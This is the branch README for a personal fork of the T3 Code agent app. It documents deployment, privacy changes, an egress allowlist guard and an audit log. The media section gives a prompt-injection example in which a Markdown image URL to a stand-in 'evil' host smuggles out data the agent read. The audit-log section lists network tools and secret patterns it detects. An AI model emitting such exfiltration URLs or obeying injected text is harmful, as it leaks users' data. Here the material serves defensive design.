# `viton` branch

Fernando's personal fork of T3 Code. **It is fully forked from upstream
(`pingdotgg/t3code`) as of 2026-12-13: we no longer merge upstream
releases.** Commit straight to `viton`; no PRs.

**Last upstream base: `v0.1.13`.**

Remotes:

- `fork`: our fork `fernandoviton/t3code`. `viton` tracks `fork/viton`, so
  push after every commit.
- `origin`: upstream `pingdotgg/t3code`, kept only for reference. Read it or
  cherry-pick a specific fix by hand when one is worth having; never merge
  it wholesale and never push to it.

## Ground rules

- Upstream files are ours now. Edit them freely, and **remove** code we
  don't want rather than gating it. Keep each diff clean and focused.
- When removing behavior, update the tests that covered it: delete them or
  flip them to assert the new behavior.
- The server and web app make no outbound internet traffic except
  Anthropic's API (through the Claude Code CLI) and our git remotes. Don't
  add features that phone home.
- Every change ships with a unit test for its logic and passes
  `vp run check:changed` (with `PATH="$PWD/node_modules/.bin:$PATH"`).
- Don't change client-facing RPC/WebSocket methods or schemas: Fernando
  still uses the stock App Store iOS app and app.t3.codes against this
  server. If an RPC returned data we no longer fetch, keep it and return
  empty data in the same shape.

## Versioning

`~/src/build-t3code.sh viton` stamps the build as
`<latest v* release tag>+viton.<short sha>` (so `0.1.13+viton.<sha>` until a
new `v*` tag is added to the fork). The Windows workflow uses the same base
tag. Since we no longer merge releases, the base stays at `v0.1.13` unless we
tag our own.

## Trying a change

Run a dev instance against a throwaway home so the real `~/.t3` and the
running service (port 3773) are untouched:

```bash
cd ~/src/t3code
PATH="$PWD/node_modules/.bin:$PATH" node scripts/dev-runner.ts dev \
  --home-dir /tmp/t3-dev-home --no-browser
# open the pairingUrl it prints (web on :5733, server on :13773)
```

## Deploying

The `t3code` user service runs `apps/server/dist/bin.mjs` from this checkout.
To deploy the latest `viton` commit, on the VM with a clean `viton` checkout:

```bash
~/src/build-t3code.sh viton        # builds in place, stamps <base>+viton.<sha>
systemctl --user restart t3code    # run yourself: it drops sessions hosted by this server
```

The build stamps the version only for the build and restores the files after.
`~/src/build-t3code.sh <tag>` checks out a release tag with
`git reset --hard`, so it **leaves `viton`**. Use it only to roll back to plain
upstream as a last resort.

## Windows installer

`.github/workflows/viton-windows.yml` builds an unsigned Windows x64
installer on GitHub Actions and publishes it as a prerelease named after the
tag, at https://github.com/fernandoviton/t3code/releases. To build one:

```bash
tag=viton-build-$(date +%Y%m%d)-1   # bump the suffix for a second build that day
git tag "$tag" && git push fork "$tag"
```

- The repository and installers are public. To bootstrap automatic updates,
  install the first updater-enabled Windows build manually. Older builds have
  no update feed.
- Windows x64 builds use `<base release>-preview.<date>.<run>`. They check
  this fork's GitHub releases over HTTPS and download newer Viton installers
  in the background. Use Settings to check manually. Restart to install when
  ready. Publishing a tag is intentional, separate from pushing `viton`.
- Keep the `SHA512: <base64>` line in the release notes. It verifies the
  downloaded installer against the release, so anyone who controls the release
  can replace both. We trust the GitHub repository and its build workflow.
  No signing service, desktop GitHub credentials or VM feed is required.
- It has the same app ID as official T3, so installing it replaces an
  official install and keeps the same settings and data.
- Unsigned, so Windows SmartScreen warns on first run ("More info" → "Run
  anyway").
- Built without upstream's Clerk/relay config, so T3 Connect sign-in isn't
  available. Direct connections to a server work.

## Features

A historical record of what the fork has added or removed. The "upstream
files touched" column was for resolving release-merge conflicts, which we no
longer do, so it doesn't need to be kept up to date for new rows.

Mobile features waiting for our own iOS build are listed in
[VITON_MOBILE_BACKLOG.md](VITON_MOBILE_BACKLOG.md).

| Feature                    | Status   | New files                                                                                                               | Upstream files touched                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |
| -------------------------- | -------- | ----------------------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Sidebar usage rings        | Deployed | `apps/web/src/components/sidebar/SidebarUsageItem.tsx`, `sidebarUsageRings.logic.ts`, `sidebarUsageRings.logic.test.ts` | `apps/web/src/components/sidebar/SidebarChrome.tsx` (swaps the Usage item); `packages/contracts/src/rpc.ts`, `apps/server/src/ws.ts`, `packages/client-runtime/src/state/server.ts` (`refreshUsage` flag on `server.refreshProviders`)                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |
| Auto-resume on by default  | Built    | none                                                                                                                    | `packages/contracts/src/settings.ts` (`autoResumeLimitedThreads` default `true`); `docs/user/thread-sidebar.md`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        |
| Click-to-load remote media | Built    | none                                                                                                                    | `apps/web/src/components/chat/ChatMarkdownMedia.tsx` (`ChatMarkdownRemoteMediaGate`, `isRemoteMarkdownMediaUri`); `apps/web/src/components/ChatMarkdown.tsx` (gates the `Direct` image/video branch and remote audio) and `ChatMarkdown.browser.test.tsx`; `apps/web/src/i18n/translations/*.json`                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                     |
| Wide chat tables           | Built    | none                                                                                                                    | `apps/web/src/components/chat/chatCanvasLayout.ts` (`tableBreakoutWidth`, clear of the details card and mini player) and its test; `ChatCanvas.tsx` (`--chat-table-breakout-width`); `apps/web/src/index.css` (`.chat-markdown-breakout` rules); `MarkdownTable.tsx` (`chat-markdown-table-frame` wrapper); `MessagesTimeline.tsx` (row clip moved to the frame); `TimelineAssistantRows.tsx` (class on assistant markdown)                                                                                                                                                                                                                                                                                                                                                                                                            |
| No product analytics       | Built    | none                                                                                                                    | Deleted `apps/server/src/telemetry/` (AnalyticsService, Identify, FeatureUsage, ProviderUsageAnalytics, DelegatedTaskAnalytics, ProviderDimensions) and its call sites in `server.ts`, `serverRuntimeStartup.ts`, `ws.ts`, `auth/RpcAuthorization.ts`, `mcp/McpHttpServer.ts`, `guest/GuestShareService.ts`, `provider/CodexChatGptAuth.ts`, `orchestration-v2/{RunExecutionService,ProviderTurnStartService,ProviderEventIngestor}.ts`; `config.ts` (no `anonymous-id`); feedback never sent and forced off for agents (`feedback/*`, `cli/feedback.ts`, `ProviderSessionManager.ts`, `environment/ServerEnvironment.ts`); web notices in `WelcomePage.tsx`, `SettingsPanels.tsx`, `state/managedPolicy.ts`; docs `internals/08_product-analytics.md`, `user/telemetry.md`, `user/faq.md`, `user/managed-policy.md`, `user/README.md` |

### No phone-home (2026-12-13)

The server and web app make no background requests to third parties:

- Links and preview tabs show local icons; no Google favicon lookups and no
  `/favicon.ico` fetches from pages a tool visited.
- Only the bundled `model-manifest.json`; nothing fetched from upstream.
- No LiteLLM price table download. Costs come from custom model prices and
  from a table an older build saved in `usage-model-rates.json`.
- No provider latest-version checks (npm, Claude/Codex release feeds,
  package-manager probes) and no background update checks for T3-managed
  Codex/Antigravity installs, so "update available" never shows. The
  "Provider update checks" setting stays in the schema for stock clients.
- No ACP Registry index download; only an index already cached is used.
- Provider event logs (raw prompts and file contents) keep roughly a day
  and roughly 64 MiB; files still being written are not deleted, so both
  limits are approximate. The long-lived record of outbound activity is the
  egress audit log below, which holds no prompts or file contents, only
  short excerpts of commands and search queries.
- The state dir, attachments and log dirs are 0700 and `statev2.sqlite`
  (with `-wal`/`-shm`) 0600, tightened on every start (POSIX only).

### Egress guard

The server refuses its own outbound HTTP(S) and WebSocket requests unless
the target host is allowed (`apps/server/src/egressGuard.ts`). `binMain.ts`
installs it right after importing `outboundHttp.ts`, before the rest of the
server loads. The `acp-mcp-bridge` and `acp-mcp-call` subcommands skip it on
purpose: they only call this server over loopback and run once per tool call.

Allowed by default:

- `api.anthropic.com`
- loopback: `localhost`, `*.localhost`, 127.0.0.0/8, `::1`
- our tailnet: `*.taila62f6c.ts.net`, 100.64.0.0/10, fd7a:115c:a1e0::/48
  (not every `*.ts.net`: other tailnets' Funnel hosts are public)
- GitHub: `github.com`, `api.github.com`, `codeload.github.com`,
  `*.githubusercontent.com`, and the media buckets it redirects to
  (`github-production-user-asset-6210df.s3.amazonaws.com`,
  `github-production-repository-file-5c1aeb.s3.amazonaws.com`,
  `github-cloud.s3.amazonaws.com`)

A refused request fails at once with `T3CODE_EGRESS_DENIED`, and the first
refusal per host is logged as a warning naming the env var below.

- `T3CODE_EGRESS_ALLOW=host1,*.example.com,192.168.1.0/24` adds hosts
  (exact, `*.` suffix, IP or CIDR) without a rebuild.
- `T3CODE_EGRESS_GUARD=off` turns the guard off (escape hatch).

Covered: global `fetch` (and so Effect's FetchHttpClient), Node's
`WebSocket`, npm undici, `http`/`https.request`/`get`, the HTML-render
SOCKS proxy that headless Chrome goes through (a rendered
`<img src="https://…">` reaches only allowed public hosts), and the T3
Connect edge TCP test. With a proxy (`HTTPS_PROXY` + `NODE_USE_ENV_PROXY`)
it checks the target host, not the proxy.

Known paths that bypass it:

- Child processes, which are separate programs: the Claude CLI, git,
  provider CLIs, `npm view` in `cloud/npmRelease.ts`, and the Preview
  browser (Chrome) navigating to URLs.
- Raw sockets: the cloud metadata probe to 169.254.169.254
  (`environment/DirectEndpoints.ts`, link-local) and local-only sockets
  (port probes, SSH tunnels, the desktop and Codex token IPC sockets).
- A fetch given its own `dispatcher`, or a global dispatcher replaced after
  startup (nothing does either today).
- The web app's own requests run in the browser, not the server: Open VSX
  theme search and Codex-supplied favicon URLs in the work log.
- The Electron main process; the server it embeds is guarded.

Refused by it now (add the host to `T3CODE_EGRESS_ALLOW` to use one):

- Headless Chrome download for previews and HTML render
  (`storage.googleapis.com`).
- Local speech model download (`huggingface.co`).
- T3 Connect relay and tunnel checks (not configured in this build).
- Cloud speech providers, Linear, Codex ChatGPT sign-in, and other
  third-party APIs.

### Egress audit log

An append-only record of every outbound operation the server and its agents
made, for looking back when something seems off.

- Where: `<state dir>/logs/egress/egress-YYYY-MM-DD.ndjson` (UTC days), so
  `~/.t3/userdata/logs/egress/` for the service and
  `%USERPROFILE%\.t3\userdata\logs\egress\` for the Windows desktop. The
  folder is 0700 and the files 0600.
- Kept 365 days (today plus the 364 before it), at most 16 MiB per day
  and about 512 MiB in total. A day that reaches its cap drops further
  records until the next UTC day and warns once. Over the total, the oldest
  closed days are deleted; a busy current day never pushes older days out.
  `T3CODE_EGRESS_LOG_DAYS=<n>` changes the days (`0` turns the log off),
  `T3CODE_EGRESS_LOG_DAY_MAX_MB=<n>` the daily cap and
  `T3CODE_EGRESS_LOG_MAX_MB=<n>` the total.
- Each line: `time`, `source`, `decision` (`allowed`/`refused`/`observed`),
  `scheme`, `host`, `port`, `method`, `path`, the first 256 characters of
  `query` plus `queryLength`, and where known `threadId`, `provider`, `tool`,
  `command` (first 512 characters, plus `commandLength`), `search`, `cwd`,
  `reason`. Never bodies or headers. Redacted from URLs, commands and
  queries: URL userinfo (up to the last `@` before the host), any
  `NAME=value`, `name: value` header or query parameter whose name contains
  token, key, secret, password, passwd, pwd, auth, sig, signature,
  credential, jwt, session or cookie (and `code` in queries), cookie
  headers, `--password`/`--token` values, `-u user:pass`, `mysql -p…`,
  `sshpass`/`docker login -p`, JWTs, and known key prefixes (`ghp_`,
  `github_pat_`, `sk-ant-`, `sk-`, `npm_`, `glpat-`, `xox?-`, `AKIA`).
  Redaction is pattern-based, so treat the log as sensitive anyway.
- Loopback traffic (localhost, 127.0.0.0/8, `::1`) is not egress and is left
  out unless it was refused. Tailnet traffic is kept.
- Writing never blocks or fails a request; a write failure warns once.
  Records made before the server configures the log are kept in memory (up
  to 2000; overflow is reported once) and written once it does. What is
  still queued at exit is written synchronously.

Sources:

- `guard`: every HTTP(S) and WebSocket request the server process makes
  (global `fetch`, undici, `http`/`https`), allowed and refused. The
  console warning stays once per host.
- `html-render-proxy`: every CONNECT headless Chrome makes while rendering
  HTML, allowed or refused (with `reason`).
- `preview-browser`: the server-driven preview Chrome connects directly, so
  it is observed, not guarded: each top-level navigation (`tool:
  "navigate"`) and each page request (`tool: "request"`) Playwright reports
  for a tab, with the tab's `threadId`. Not covered: service-worker
  requests, which Playwright reports apart from the page.
- `agent-tool`: what agents asked for, read from the provider-agnostic turn
  items (Claude, Codex and the other adapters): shell commands that can
  reach the network (a URL; tools such as curl, wget, ssh, scp, rsync, nc,
  socat, nmap, aria2c, gh, docker, also by path or as `.exe`; PowerShell's
  Invoke-WebRequest/Invoke-RestMethod/iwr/irm/BITS/WebClient;
  `/dev/tcp`; git push/pull/fetch/clone; package installs, publishes and
  views; `go get`; python/node/perl/ruby/deno one-liners that use
  sockets or HTTP; plain local commands and script runs such as `npm test`
  or `pnpm run build` are skipped to keep the log small); WebFetch URLs;
  WebSearch queries; and tools whose name suggests fetching or browsing
  (`*navigate*`, `*fetch*`, `*download*`, …) or whose input has a URL,
  with that URL. `decision: "observed"`: this is what the agent requested,
  not proof of traffic. One record per tool call.
- `child-process`: server-run Git remote operations (fetch, pull, push,
  clone, ls-remote, `remote update`, `submodule update`) with the remote's
  URL resolved locally by `git ls-remote --get-url`, and the `npm view`
  release lookup in `cloud/npmRelease.ts`.

Not covered: the connections a Bash-spawned process makes itself (only its
command line is recorded, and only if it looks network-capable), the Claude
CLI's and other provider CLIs' own traffic, subrequests a Playwright MCP
browser makes beyond the navigate call, `gh` CLI calls, the web app's own
requests in the browser, and the Electron main process.

Examples (on the VM):

```bash
cd ~/.t3/userdata/logs/egress
# Hosts other than Anthropic contacted in the last day
jq -r 'select(.time >= (now - 86400 | todate) and .host != null and .host != "api.anthropic.com") | "\(.time) \(.source) \(.decision) \(.host) \(.path // .command // "")"' egress-*.ndjson
# Everything the guard or proxy refused
jq -c 'select(.decision == "refused")' egress-*.ndjson
# Everything recorded for one thread
jq -c --arg t "<threadId>" 'select(.threadId == $t)' egress-*.ndjson
# Unique hosts per source, most frequent first
jq -r '[.source, (.host // "-")] | @tsv' egress-*.ndjson | sort | uniq -c | sort -rn
```

### Sidebar usage rings

The sidebar's Usage button shows one gauge per provider reporting limits,
Claude Code first and Codex second. The outer ring shows session usage in
Claude orange or the theme foreground for Codex. The inner blue ring shows
weekly usage, preferring Claude's all-models window. Each ring turns red at
90% used.

Hover for percentages and reset times grouped by provider. When neither
provider reports limits, the button shows a chart icon. Hovering or clicking
requests fresh readings even in this state, at most once every 30 seconds per
instance. Clicking always opens the Usage page.

The data is the provider snapshot T3 already streams to the web app
(`ServerProvider.usageLimits`, read through
`presentationsWithProvidersAtom` like the Usage page), pooled across environments with the same
helpers as the Usage page. On its own it goes stale: background checks only
run while a T3 window is focused, Claude's usage probe is cached for 5
minutes, and `rate_limit_event`s during turns are sparse. Hence the forced
read on hover, which sends `refreshUsage` to drop that instance's probe
cache.

Ideas for later:

- Amber warning tier before red.

### One-off scheduled messages (dropped)

Upstream shipped its own **Once** trigger and thread picker in `v0.1.13`
(#28104), so the `v0.1.13` merge took upstream's version and dropped ours,
including the thread menu's **Schedule message…** entry.

### Click-to-load remote media

A document the agent reads can steer what it writes, and a remote image's
URL can carry what it read to anyone (`![](https://evil/?d=<data>)`). So
rendered Markdown never fetches remote `http(s)://` or `//` images, video, or
audio on its own: each shows a placeholder with its alt text and host, and
**Load** fetches only that item. Workspace files and attachments load as
before. Images and videos in pull request bodies and comments are gated too,
even though the server fetches them (with the user's GitHub credential);
changed image files in a PR's code tab still load, since they come from the
PR's own repository at its commit.

There is deliberately no page-wide CSP for this: the web app reaches
user-configured environments over arbitrary http(s) origins.

### Direct pairing links

Pairing links and QR codes in Settings → Sharing & access always point at
the server's own `/pair` page, e.g.
`https://agents.taila62f6c.ts.net/pair#token=…`. Upstream sent HTTPS
endpoints through its hosted app (`app.t3.codes/pair?host=…`), which paired
upstream's web app instead of ours and told app.t3.codes the server's
address. The QR panel lists the steps for pairing a phone and adding the
app to the iPhone home screen. Landed in `b3994663f7` (committed together
with the pull request media change).

### Wide chat tables

A table at the top level of an assistant reply can grow wider than the
prose column, centered on it, up to 72rem (the Wide chat width). The band
comes from ChatCanvas's layout, so it stays clear of the floating details
card and a mini player. The table is never narrower than the prose, and
anything wider still scrolls.
